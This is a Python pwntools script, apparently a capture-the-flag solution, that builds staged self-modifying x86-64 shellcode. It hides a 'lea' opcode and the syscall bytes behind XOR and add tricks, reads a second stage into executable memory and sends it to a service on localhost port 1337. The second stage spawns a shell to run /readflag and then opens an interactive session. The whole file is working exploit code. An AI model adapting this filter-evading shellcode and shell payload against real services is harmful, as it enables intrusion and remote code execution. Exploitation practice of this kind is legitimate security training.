# SPDX-FileCopyrightText: 2026 xtea418
#
# SPDX-License-Identifier: GPL-3.0-or-later

from __future__ import annotations

from keystone import KS_ARCH_X86, KS_MODE_64, Ks
from pwn import asm as pasm
from pwn import (
    context,
    fit,
    p8,
    pause,
    remote,
    shellcraft,
)

context.arch = "amd64"


def asm(*args, **kwargs) -> bytes:
    """Assemble x64 assembly with keystone.

    return the assembled instructions & the count
    """

    ks = Ks(KS_ARCH_X86, KS_MODE_64)
    assembled, _count = ks.asm(*args, **kwargs, as_bytes=True)
    return assembled


def main():
    # stage 1 -- get rip into esp (constructr `lea rsp, [rip]`)
    sc = b""
    target = asm("lea esp, [rip]")

    # store the next 4 bytes in esi
    sc += asm("xor esi, [rip]")

    # we now use sil to construct 0x8d (the first byte for lea)
    sc += (mrow := asm("add [rip], sil"))
    byte_for_adding = mrow[0]

    sc += p8(target[0] - byte_for_adding) + target[1:]
    # stage one done, esp now holds rip

    # stage 2 -- read(stdin, rwx_page, 0x50)
    sc += asm("push rsp")
    sc += asm("pop rsi")

    sc += asm("push 0x50")
    sc += asm("pop rdx")

    sc += asm("push 0x353f")
    sc += asm("pop rbp")

    # recover syscall (0x3030 ^ 0x353f = 0x050f)
    sc += asm("xor [rip], bp")
    sc += b"\x30\x30"

    print(sc)
    print(sc.hex())
    print(len(sc))

    # rem = process(["./chal"])
    rem = remote("localhost", 1337)
    # gdb.attach(rem)

    # stage 3 -- call /readflag
    sc2 = b""

    # prevent cancer
    sc2 += asm("add rsp, 0x400")

    sc2 += pasm(shellcraft.sh())

    print(sc2)
    print(sc2.hex())
    print(len(sc2))

    pause()
    rem.send(sc)
    rem.send(b"")
    rem.sendline(b"")

    pl2 = fit(
            {
                0x0: b"\x00/readflag\x00",
                20: sc2,
            }
        )
    print((sc+pl2).hex())
    pause()
    rem.send(pl2)


    rem.shutdown("send")

    rem.interactive()


if __name__ == "__main__":
    main()
